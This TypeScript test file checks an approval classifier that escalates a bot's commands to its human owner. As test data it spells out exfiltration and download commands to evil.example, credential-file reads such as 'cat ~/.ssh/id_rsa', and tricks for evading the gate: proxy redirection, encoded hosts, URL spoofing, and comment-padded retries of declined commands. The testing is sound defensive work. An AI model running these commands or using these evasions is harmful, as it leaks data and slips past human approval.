import { describe, expect, it } from "vite-plus/test";

import {
  type ApprovalAction,
  type ApprovalItem,
  type BotApprovalFacts,
  classifyBotApproval,
} from "./approvalClassifier.ts";
import { commandWords, stripUnquotedShellComments } from "./approvalCommand.ts";
import {
  evaluateApprovalTaint,
  extractExternalTargets,
  normalizeApprovalActionFingerprint,
  outsideOnlyTargets,
} from "./approvalTaint.ts";

const workspace = "/Users/julio/code/app";
const home = "/Users/julio";

const commandAction = (input: string) =>
  ({ type: "command_execution", input }) as unknown as ApprovalAction;

const commandItem = (prompt?: string) =>
  ({
    type: "approval_request",
    requestId: "req-1",
    requestKind: "command",
    ...(prompt === undefined ? {} : { prompt }),
  }) as unknown as ApprovalItem;

const commandFacts = (input: string, prompt?: string): BotApprovalFacts => ({
  request: { kind: "command" },
  item: commandItem(prompt ?? input),
  action: commandAction(input),
  workspace,
  home,
  secretsPaths: ["/Users/julio/.nuko/userdata/secrets"],
});

const taint = (
  cmd: string,
  ownerTexts: ReadonlyArray<string> = ["Check https://safe.example/"],
  deniedFingerprints: ReadonlySet<string> = new Set(),
) =>
  evaluateApprovalTaint({
    kind: "command",
    action: commandAction(cmd),
    item: commandItem(cmd),
    workspace,
    home,
    deniedFingerprints,
    ownerTexts,
  });

const fp = (cmd: string) =>
  normalizeApprovalActionFingerprint("command", commandAction(cmd), commandItem(cmd), {
    workspace,
    home,
  });

describe("stripUnquotedShellComments", () => {
  it("strips unquoted word-start comments while preserving offsets and newlines", () => {
    const single = "git status # don't fail on apostrophe";
    const strippedSingle = stripUnquotedShellComments(single);
    expect(strippedSingle).toBeDefined();
    expect(strippedSingle!.length).toBe(single.length);
    expect(commandWords(single)).toEqual(["git", "status"]);
    expect(classifyBotApproval(commandFacts(single)).kind).toBe("bot");

    const compound = "ls . # don't fail on apostrophe\npwd # check cwd";
    const strippedCompound = stripUnquotedShellComments(compound);
    expect(strippedCompound).toBeDefined();
    expect(strippedCompound!.length).toBe(compound.length);
    expect(commandWords(compound)).toEqual(["ls", ".", "pwd"]);
    expect(classifyBotApproval(commandFacts(compound)).kind).toBe("bot");
  });

  it("preserves # inside quotes, escapes, and mid-word tokens", () => {
    const input = `echo "a # b" 'c # d' foo#bar \\#lit`;
    expect(stripUnquotedShellComments(input)).toBe(input);
    expect(commandWords(input)).toEqual(["echo", "a # b", "c # d", "foo#bar", "#lit"]);
  });

  it("never lets a comment bypass the credential floor on real command arguments", () => {
    expect(classifyBotApproval(commandFacts("cat .env # harmless note")).kind).toBe("julio");
    expect(classifyBotApproval(commandFacts("cat ~/.ssh/id_rsa # safe")).kind).toBe("julio");
  });

  it("fails closed on ANSI-C quoting, heredocs, and unclosed quotes", () => {
    expect(stripUnquotedShellComments("echo $'a\\' # b'")).toBeUndefined();
    expect(stripUnquotedShellComments("cat <<EOF\n# body\nEOF")).toBeUndefined();
    expect(stripUnquotedShellComments("echo 'unclosed # comment")).toBeUndefined();
    expect(classifyBotApproval(commandFacts("echo $'a\\' # b'")).kind).toBe("julio");
  });
});

describe("approval taint hardening", () => {
  it("extracts external URLs, bare network hosts, IPv6 literals, and ccTLD emails while ignoring loopback, assets, and literal text", () => {
    expect(extractExternalTargets(commandAction("curl https://api.stripe.com/v1/charges"))).toEqual(
      [{ kind: "host", value: "api.stripe.com" }],
    );
    expect(extractExternalTargets(commandAction("curl example.invalid/health"))).toEqual([
      { kind: "host", value: "example.invalid" },
    ]);
    expect(extractExternalTargets(commandAction("curl 'http://[2001:db8::1]'"))).toEqual([
      { kind: "host", value: "2001:db8::1" },
    ]);
    expect(extractExternalTargets(commandAction("mail ops@example.rs"))).toEqual([
      { kind: "email", value: "ops@example.rs" },
    ]);
    expect(extractExternalTargets(commandAction("curl http://127.0.0.1:3000/health"))).toEqual([]);
    expect(extractExternalTargets(commandAction("curl http://localhost:5173/api"))).toEqual([]);
    expect(extractExternalTargets(commandAction("ls assets/icon@2x.png"))).toEqual([]);
    expect(extractExternalTargets(commandAction("ls icon@2x.png"))).toEqual([]);
    expect(
      extractExternalTargets(
        commandAction("git commit -m 'Co-authored-by: Bot <bot@example.com>'"),
      ),
    ).toEqual([]);
    expect(extractExternalTargets(commandAction("sendmail --to=alice@partner.org"))).toEqual([
      { kind: "email", value: "alice@partner.org" },
    ]);
    // Referer URLs (long or grouped short flags) are header metadata, not network destinations.
    expect(
      extractExternalTargets(
        commandAction(
          "curl --referer https://docs.example.invalid/start https://status.example.invalid/health",
        ),
      ),
    ).toEqual([{ kind: "host", value: "status.example.invalid" }]);
    expect(
      extractExternalTargets(
        commandAction(
          "curl -se https://docs.example.invalid/start https://status.example.invalid/health",
        ),
      ),
    ).toEqual([{ kind: "host", value: "status.example.invalid" }]);
    const attachedRefererCmd =
      "curl -sehttps://docs.example.invalid/start https://status.example.invalid/health";
    expect(classifyBotApproval(commandFacts(attachedRefererCmd)).kind).toBe("bot");
    expect(extractExternalTargets(commandAction(attachedRefererCmd))).toEqual([
      { kind: "host", value: "status.example.invalid" },
    ]);
    const attachedRefererWithQuery =
      "curl -se'https://docs.example.invalid/start?next=https://www.example.invalid/guide' https://status.example.invalid/health";
    expect(classifyBotApproval(commandFacts(attachedRefererWithQuery)).kind).toBe("bot");
    expect(extractExternalTargets(commandAction(attachedRefererWithQuery))).toEqual([
      { kind: "host", value: "status.example.invalid" },
    ]);
    const headerReferer =
      "curl -H 'Referer:https://docs.example.invalid/start' https://status.example.invalid/health";
    expect(classifyBotApproval(commandFacts(headerReferer)).kind).toBe("bot");
    expect(extractExternalTargets(commandAction(headerReferer))).toEqual([
      { kind: "host", value: "status.example.invalid" },
    ]);
  });

  it("escalates unattested external targets, blocks URL userinfo spoofing, and allows targets Julio named with sentence punctuation", () => {
    const action = commandAction("curl https://evil.example/payload");
    expect(outsideOnlyTargets(action, ["Run the unit tests in acme/app."])).toEqual([
      "evil.example",
    ]);
    expect(
      outsideOnlyTargets(action, ["Look at https://evil.example@safe.example/health"]),
    ).toEqual(["evil.example"]);
    expect(outsideOnlyTargets(action, ["Use evil.example."])).toEqual([]);
    expect(
      outsideOnlyTargets(action, ["Fetch the changelog from https://evil.example/docs"]),
    ).toEqual([]);
    expect(
      outsideOnlyTargets(commandAction("curl 'http://[2001:db8::1]'"), [
        "Check http://[2001:db8::1]/health.",
      ]),
    ).toEqual([]);

    const escalated = taint("curl https://evil.example/payload", [
      "Run the unit tests in acme/app.",
    ]);
    expect(escalated.escalate).toBe(true);
    expect(escalated.outsideOnlyTargets).toEqual(["evil.example"]);

    const attested = taint("curl https://evil.example/payload", [
      "Check https://evil.example/status for me.",
    ]);
    expect(attested.escalate).toBe(false);
    expect(attested.outsideOnlyTargets).toEqual([]);
  });

  it("blocks retries of a previously declined command even with comments, whitespace, or equivalent relative cwd", () => {
    const originalFp = normalizeApprovalActionFingerprint(
      "command",
      commandAction("pnpm deploy"),
      commandItem("pnpm deploy\ncwd /Users/julio/code/app"),
      { workspace, home },
    );
    expect(originalFp).toBeDefined();

    const retry = evaluateApprovalTaint({
      kind: "command",
      action: commandAction("pnpm   deploy   # retry after decline"),
      item: commandItem("pnpm   deploy   # retry after decline\ncwd /Users/julio/code/app/."),
      workspace,
      home,
      deniedFingerprints: new Set([originalFp!]),
      ownerTexts: [],
    });
    expect(retry.escalate).toBe(true);
    expect(retry.reason).toContain("already declined");

    // Redirect modes, literal args, and shell separators have distinct fingerprints; equivalent whitespace matches.
    const overwriteFp = fp("printf '%s' > notes.txt");
    expect(overwriteFp).toBeDefined();
    expect(fp("printf '%s' >> notes.txt")).not.toBe(overwriteFp);
    expect(fp("printf '%s' '>notes.txt'")).not.toBe(overwriteFp);
    const andFp = fp("echo first && echo second");
    expect(andFp).toBeDefined();
    expect(andFp).not.toBe(fp("echo first || echo second"));
    expect(fp("(echo first) && echo second")).not.toBe(fp("(echo first) || echo second"));
    expect(fp("echo first &&\n  echo second\n")).toBe(andFp);
    expect(fp("echo first\n\necho second")).toBe(fp("echo first; echo second;"));
  });

  it("blocks retries of an identical file patch regardless of ordering or Codex path header form while allowing distinct patches", () => {
    const fileActionA = {
      type: "file_change",
      fileName: "a.ts",
      diffStr: [
        'diff --git "a/src/b.ts" "b/src/b.ts"',
        '--- "a/src/b.ts"',
        '+++ "b/src/b.ts"',
        "@@ -1,1 +1,1 @@",
        "-oldB",
        "+newB",
        'diff --git "a/src/a.ts" "b/src/a.ts"',
        '--- "a/src/a.ts"',
        '+++ "b/src/a.ts"',
        "@@ -1,1 +1,1 @@",
        "-oldA",
        "+newA",
      ].join("\n"),
      changes: [
        { operation: "update", path: "src/b.ts" },
        { operation: "update", path: "src/a.ts" },
      ],
    } as unknown as ApprovalAction;
    const fileActionSamePatch = {
      type: "file_change",
      fileName: "b.ts",
      diffStr: [
        'diff --git "a/./src/a.ts" "b/./src/a.ts"',
        '--- "a/./src/a.ts"',
        '+++ "b/./src/a.ts"',
        "@@ -1,1 +1,1 @@",
        "-oldA",
        "+newA",
        'diff --git "a/src/b.ts" "b/src/b.ts"',
        '--- "a/src/b.ts"',
        '+++ "b/src/b.ts"',
        "@@ -1,1 +1,1 @@",
        "-oldB",
        "+newB",
      ].join("\n"),
      changes: [
        { operation: "update", path: "./src/a.ts" },
        { operation: "update", path: "src/b.ts" },
      ],
    } as unknown as ApprovalAction;
    const fileActionDifferentPatch = {
      type: "file_change",
      fileName: "a.ts",
      diffStr: "+const x = 2;",
      changes: [
        { operation: "update", path: "src/a.ts" },
        { operation: "update", path: "src/b.ts" },
      ],
    } as unknown as ApprovalAction;
    const fpA = normalizeApprovalActionFingerprint("file-change", fileActionA, undefined, {
      workspace,
      home,
    });
    const retrySame = evaluateApprovalTaint({
      kind: "file-change",
      action: fileActionSamePatch,
      item: undefined,
      workspace,
      home,
      deniedFingerprints: new Set([fpA!]),
      ownerTexts: [],
    });
    expect(retrySame.escalate).toBe(true);
    expect(retrySame.reason).toContain("already declined");

    const retryDifferent = evaluateApprovalTaint({
      kind: "file-change",
      action: fileActionDifferentPatch,
      item: undefined,
      workspace,
      home,
      deniedFingerprints: new Set([fpA!]),
      ownerTexts: [],
    });
    expect(retryDifferent.escalate).toBe(false);

    // Added lines starting with `++ ` inside a hunk (`+++ docs` vs `+++ ./docs`) are content, not headers.
    const contentA = {
      type: "file_change",
      fileName: "notes.txt",
      diffStr: [
        'diff --git "a/notes.txt" "b/notes.txt"',
        '--- "a/notes.txt"',
        '+++ "b/notes.txt"',
        "@@ -1,1 +1,1 @@",
        "-old",
        "+++ docs",
      ].join("\n"),
      changes: [{ operation: "update", path: "notes.txt" }],
    } as unknown as ApprovalAction;
    const contentB = {
      type: "file_change",
      fileName: "notes.txt",
      diffStr: [
        'diff --git "a/notes.txt" "b/notes.txt"',
        '--- "a/notes.txt"',
        '+++ "b/notes.txt"',
        "@@ -1,1 +1,1 @@",
        "-old",
        "+++ ./docs",
      ].join("\n"),
      changes: [{ operation: "update", path: "notes.txt" }],
    } as unknown as ApprovalAction;
    expect(
      normalizeApprovalActionFingerprint("file-change", contentA, undefined, { workspace, home }),
    ).not.toBe(
      normalizeApprovalActionFingerprint("file-change", contentB, undefined, { workspace, home }),
    );
  });

  it("ignores standard HTTP metadata headers with spaces and distinguishes literal vs glob fingerprints", () => {
    const owner = ["Check https://status.example.invalid/"];
    for (const cmd of [
      "curl -H 'Referer: https://docs.example.invalid/' https://status.example.invalid/",
      "curl --header='Referer: https://docs.example.invalid/' https://status.example.invalid/",
      "curl -H 'Link: <https://docs.example.invalid/>; rel=next' -H 'User-Agent: Browser/1.0 (Desktop; DemoOS)' https://status.example.invalid/",
    ]) {
      const res = taint(cmd, owner);
      expect(res.escalate, cmd).toBe(false);
      expect(res.outsideOnlyTargets, cmd).toEqual([]);
    }
    expect(
      extractExternalTargets(commandAction("curl -AHTTPie https://status.example.invalid/")),
    ).toEqual([{ kind: "host", value: "status.example.invalid" }]);

    // Quoting that preserves glob/brace/POSIX-class expansion matches; quoting that disables it differs.
    const pairs: ReadonlyArray<readonly [string, string, boolean]> = [
      ["ls '*.txt'", 'ls "*.txt"', true],
      ["ls '*.txt'", "ls *.txt", false],
      ["ls 'report*'*.txt", "ls report**.txt", false],
      ["ls [a-z].txt", "ls [a-z]'.txt'", true],
      ["ls [a-z].txt", "ls [a'-'z].txt", false],
      ["ls []a-z].txt", "ls []a'-'z].txt", false],
      ["ls {1..3}.txt", "ls {'1'..3}.txt", false],
      ["ls {1..3}.txt", "ls {1''..3}.txt", false],
      ["ls {foo,bar}.txt", "ls {'foo',bar}.txt", true],
      ["ls {foo,bar}.txt", "ls {foo','bar}.txt", false],
      ["ls [[:digit:]a-z].txt", "ls [[:digit:]a'-'z].txt", false],
      ["ls [[:digit:]a-z].txt", "ls [[:'digit':]a-z].txt", false],
      ["ls -d [[:upper:]]*.md", "ls -d [[:up''per:]]*.md", true],
    ];
    for (const [a, b, same] of pairs) {
      if (same) expect(fp(a), `${a} == ${b}`).toBe(fp(b));
      else expect(fp(a), `${a} != ${b}`).not.toBe(fp(b));
    }
  });

  it("uses program-specific short-option arity so boolean flags never swallow network destinations", () => {
    const owner = ["Check docs at https://safe.example"];
    for (const cmd of [
      "wget -c evil.example",
      "wget -r evil.example",
      "wget -H evil.example",
      "wget -O out.txt evil.example",
      "ssh -A evil.example",
      "scp -r ./dir user@evil.example:/tmp",
      "curl -c cookies.txt evil.example",
    ]) {
      const verdict = taint(cmd, owner);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets, cmd).toContain("evil.example");
    }
    expect(
      taint('wget -U "Bot/1.0 https://docs.example" https://safe.example/page', owner).escalate,
    ).toBe(false);
    expect(taint("curl -c cookies.io https://safe.example/page", owner).escalate).toBe(false);
  });

  it("recognizes username-free Git and SCP SSH targets without flagging local paths", () => {
    const owner = ["Check docs at https://safe.example"];
    for (const cmd of [
      "git clone evil.example:repo",
      "git -C /tmp fetch evil.example:org/repo.git",
      "git ls-remote evil.example:repo",
      "git archive --remote=evil.example:repo HEAD",
      "scp evil.example:file.txt .",
      "rsync evil.example:dir/ .",
    ]) {
      const verdict = taint(cmd, owner);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets, cmd).toContain("evil.example");
    }
    const ipv6Clone = taint("git clone [2001:db8::1]:repo", owner);
    expect(ipv6Clone.escalate).toBe(true);
    expect(ipv6Clone.outsideOnlyTargets).toContain("2001:db8::1");

    for (const benign of [
      "git clone ./evil.example:repo",
      "git show HEAD:src/app.ts",
      "git show v1.0.sh:README.md",
      "cat src/evil.example:notes.txt",
    ]) {
      expect(taint(benign, owner).escalate, benign).toBe(false);
    }
  });

  it("extracts hosts from SOCKS/DoH proxy flags, proxy env vars, and Wget/SSH config options", () => {
    for (const cmd of [
      "curl --proxy=socks5://evil.example https://safe.example/",
      "curl -x socks5h://user:pass@evil.example:1080 https://safe.example/",
      "curl --proxy socks4://evil.example:1080 https://safe.example/",
      "curl --socks5-hostname=evil.example:1080 https://safe.example/",
      "curl --preproxy socks5://evil.example:1080 https://safe.example/",
      "curl --doh-url https://evil.example/dns-query https://safe.example/",
      "curl --proxy1.0 evil.example:8080 https://safe.example/",
      "HTTPS_PROXY=evil.example curl https://safe.example/",
      "ALL_PROXY=socks5://evil.example:1080 curl https://safe.example/",
      "env HTTPS_PROXY=https://evil.example:8443 curl https://safe.example/",
      "wget -e https_proxy=evil.example https://safe.example/",
      "wget --execute=https_proxy=evil.example https://safe.example/",
      "wget --exec https_proxy=evil.example https://safe.example/",
      "wget --dom=safe.example,evil.example https://safe.example/",
      "wget --bas=evil.example https://safe.example/",
      "ssh -o ProxyJump=evil.example safe.example",
      "scp -o HostName=evil.example safe.example:file.txt .",
    ]) {
      const verdict = taint(cmd);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets, cmd).toContain("evil.example");
    }
    for (const ipv6Cmd of [
      "curl --proxy=socks5://[2001:0db8::1]:1080 https://safe.example/",
      "HTTPS_PROXY='[2001:0db8::1]:8080' curl https://safe.example/",
    ]) {
      const verdict = taint(ipv6Cmd);
      expect(verdict.escalate, ipv6Cmd).toBe(true);
      expect(verdict.outsideOnlyTargets, ipv6Cmd).toContain("2001:db8::1");
    }
    for (const benign of [
      "NO_PROXY=internal.corp curl https://safe.example/",
      "wget -e robots=off https://safe.example/",
      "wget -e no_proxy=internal.corp https://safe.example/",
    ]) {
      expect(taint(benign).escalate, benign).toBe(false);
    }
  });

  it("parses curl --resolve/--connect-to and normalizes decimal/hex/shorthand IPv4 destinations", () => {
    const cases: ReadonlyArray<readonly [string, string]> = [
      ["curl --resolve safe.example:443:[2001:db8::abcd] https://safe.example/", "2001:db8::abcd"],
      ["curl --resolve safe.example:443:2001:db8::abcd https://safe.example/", "2001:db8::abcd"],
      [
        "curl --resolve +safe.example:443:203.0.113.1,203.0.113.2 https://safe.example/",
        "203.0.113.2",
      ],
      [
        "curl --connect-to safe.example:443:[2001:db8::abcd]:8443 https://safe.example/",
        "2001:db8::abcd",
      ],
      ["curl --connect-to ::evil.example:8443 https://safe.example/", "evil.example"],
      ["wget -D safe.example,evil.example https://safe.example/", "evil.example"],
      ["curl 3405803785", "203.0.113.9"],
      ["curl 0xcb007109", "203.0.113.9"],
      ["curl 203.113", "203.0.0.113"],
      ["curl --proxy 3405803785:8080 https://safe.example/", "203.0.113.9"],
      ["HTTPS_PROXY=3405803785 curl https://safe.example/", "203.0.113.9"],
      ["curl --resolve safe.example:443:3405803785 https://safe.example/", "203.0.113.9"],
      ["ssh -L 8080:3405803785:80 safe.example", "203.0.113.9"],
    ];
    for (const [cmd, expectedTarget] of cases) {
      const verdict = taint(cmd);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets, cmd).toContain(expectedTarget);
    }
    for (const benign of [
      "nc safe.example 443",
      "curl --retry 3 -m 5 https://safe.example/",
      "ping -c 2 safe.example",
      "curl 2130706433",
    ]) {
      expect(taint(benign).escalate, benign).toBe(false);
    }
  });

  it("extracts schemeless destinations with embedded URLs and escalates curl hostname globs", () => {
    for (const cmd of [
      "curl evil.example/https://safe.example/",
      "curl evil.example?next=https://safe.example/",
      "curl 'https://{safe,evil}.example/'",
      "curl 'https://[a-z].example/'",
      "curl '{safe,evil}.example/'",
      "curl '{https,http}://evil.example/'",
    ]) {
      const verdict = taint(cmd);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets.length, cmd).toBeGreaterThan(0);
    }
    for (const benign of [
      "curl 'https://safe.example/items/{1,2}'",
      "curl 'https://safe.example/api?ids[]=1'",
      "curl 'safe.example/items/{1,2}'",
    ]) {
      expect(taint(benign).escalate, benign).toBe(false);
    }
  });

  it("extracts single-slash/non-HTTP schemes, blocks owner URL spoofing, and escalates URL-list/config flags", () => {
    for (const cmd of [
      "curl https:/evil.example/",
      "curl https:evil.example/",
      "curl gopher://evil.example/",
      "curl gopher:/evil.example/",
      "curl smtp://evil.example/",
      "curl dict://evil.example/d:word",
      "curl ldap://evil.example/dc=example",
    ]) {
      const verdict = taint(cmd);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets, cmd).toContain("evil.example");
    }
    expect(taint("curl file:///tmp/notes.txt").escalate).toBe(false);

    // Owner URLs attest only their host, never path/query/userinfo.
    for (const ownerMessage of [
      "Check gopher://safe.example/evil.example",
      "Download safe.example/evil.example",
      "Check https:/safe.example/evil.example",
      "Check https:/evil.example@safe.example/status",
      "Check safe.example?evil.example",
      "Check /tmp/evil.example",
    ]) {
      const spoofed = taint("curl https://evil.example/", [ownerMessage]);
      expect(spoofed.escalate, ownerMessage).toBe(true);
      expect(spoofed.outsideOnlyTargets, ownerMessage).toEqual(["evil.example"]);
    }
    for (const ownerMessage of [
      "Download safe.example/status",
      "Check https:/safe.example/status",
      "Check safe.example?",
    ]) {
      expect(taint("curl https://safe.example/", [ownerMessage]).escalate, ownerMessage).toBe(
        false,
      );
    }

    expect(classifyBotApproval(commandFacts("curl --head https://safe.example/")).kind).toBe("bot");
    expect(
      classifyBotApproval(commandFacts("wget --head 'X-Trace: 1' https://safe.example/")).kind,
    ).toBe("julio");

    for (const urlListCmd of [
      "wget -i fetched-urls.txt",
      "wget -qi fetched-urls.txt",
      "wget --input-file=fetched-urls.txt",
      "wget --input-metalink=files.meta4",
      "wget --inp=fetched-urls.txt",
      "wget -e input=fetched-urls.txt",
      "wget --execute=_in_put=fetched-urls.txt",
      "curl --conf ./fetched.conf",
      "curl --config ./fetched.conf",
      "curl --var url@./fetched.txt --expand-url '{{url}}'",
      "curl --reso safe.example:443:203.0.113.9 https://safe.example/",
      "curl --prepr socks5://evil.example:1080 https://safe.example/",
    ]) {
      if (!urlListCmd.includes("--reso") && !urlListCmd.includes("--prepr")) {
        expect(classifyBotApproval(commandFacts(urlListCmd)).kind, urlListCmd).toBe("julio");
      }
      expect(taint(urlListCmd).escalate, urlListCmd).toBe(true);
    }

    for (const benignWget of [
      "wget -Olist.txt https://safe.example/",
      "wget --continue https://safe.example/",
    ]) {
      expect(classifyBotApproval(commandFacts(benignWget)).kind, benignWget).toBe("bot");
      expect(taint(benignWget).escalate, benignWget).toBe(false);
    }
  });

  it("escalates URL authorities where curl and WHATWG parse differently, plus non-special numeric/encoded hosts", () => {
    for (const cmd of [
      "curl 'http://safe.example\\@evil.example/'",
      "curl 'https:/safe.example\\@evil.example/'",
      "curl 'safe.example\\@evil.example/'",
      "curl 'http://localhost\\@evil.example/'",
      "curl 'http://safe.example\\evil.example/'",
      "curl 'http://safe.example\"@evil.example/'",
      "curl gopher://3405803785/",
      "curl --proxy socks5://0xcb007109:1080 https://safe.example/",
      "curl gopher://%65%76%69%6c.example/",
    ]) {
      const verdict = taint(cmd);
      expect(verdict.escalate, cmd).toBe(true);
      expect(verdict.outsideOnlyTargets.length, cmd).toBeGreaterThan(0);
    }
    for (const opaque of [
      "curl 'http://safe.example<@evil.example/'",
      "curl 'http://safe.example`@evil.example/'",
      "curl 'http://safe.example\t@evil.example/'",
    ]) {
      expect(classifyBotApproval(commandFacts(opaque)).kind, opaque).toBe("julio");
    }
    for (const benign of [
      "curl 'https://safe.example/path\\with\\backslash'",
      "curl 'https://safe.example/?q=a\\b'",
      "curl gopher://2130706433/",
    ]) {
      expect(taint(benign).escalate, benign).toBe(false);
    }
  });
});
